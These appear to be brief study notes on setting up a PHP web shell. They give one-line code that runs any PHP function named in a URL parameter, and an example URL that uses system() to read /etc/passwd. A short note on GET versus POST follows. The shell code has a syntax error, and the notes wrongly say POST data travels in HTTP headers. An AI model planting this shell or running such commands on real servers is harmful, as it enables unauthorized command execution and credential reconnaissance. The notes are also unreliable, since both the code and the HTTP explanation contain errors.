# Set up PHP shell and inputting paramters through URL

`<?php $_GET['first]($_GET['second']);?>`

This would set up a shell in which you could execute a command through the url such as `http://192.168.31.134/shell.php?first=system&second=cat+/etc/passwd`

This functions by the first GET method aligning with the 'first' in the URL, and the second GET method aligning with 'second'. These would then read in the script as system(cat passwd). 

# GET and POST

the `GET` method works by sending the information in the page request, whereas the `POST` method works by the information in HTTP headers

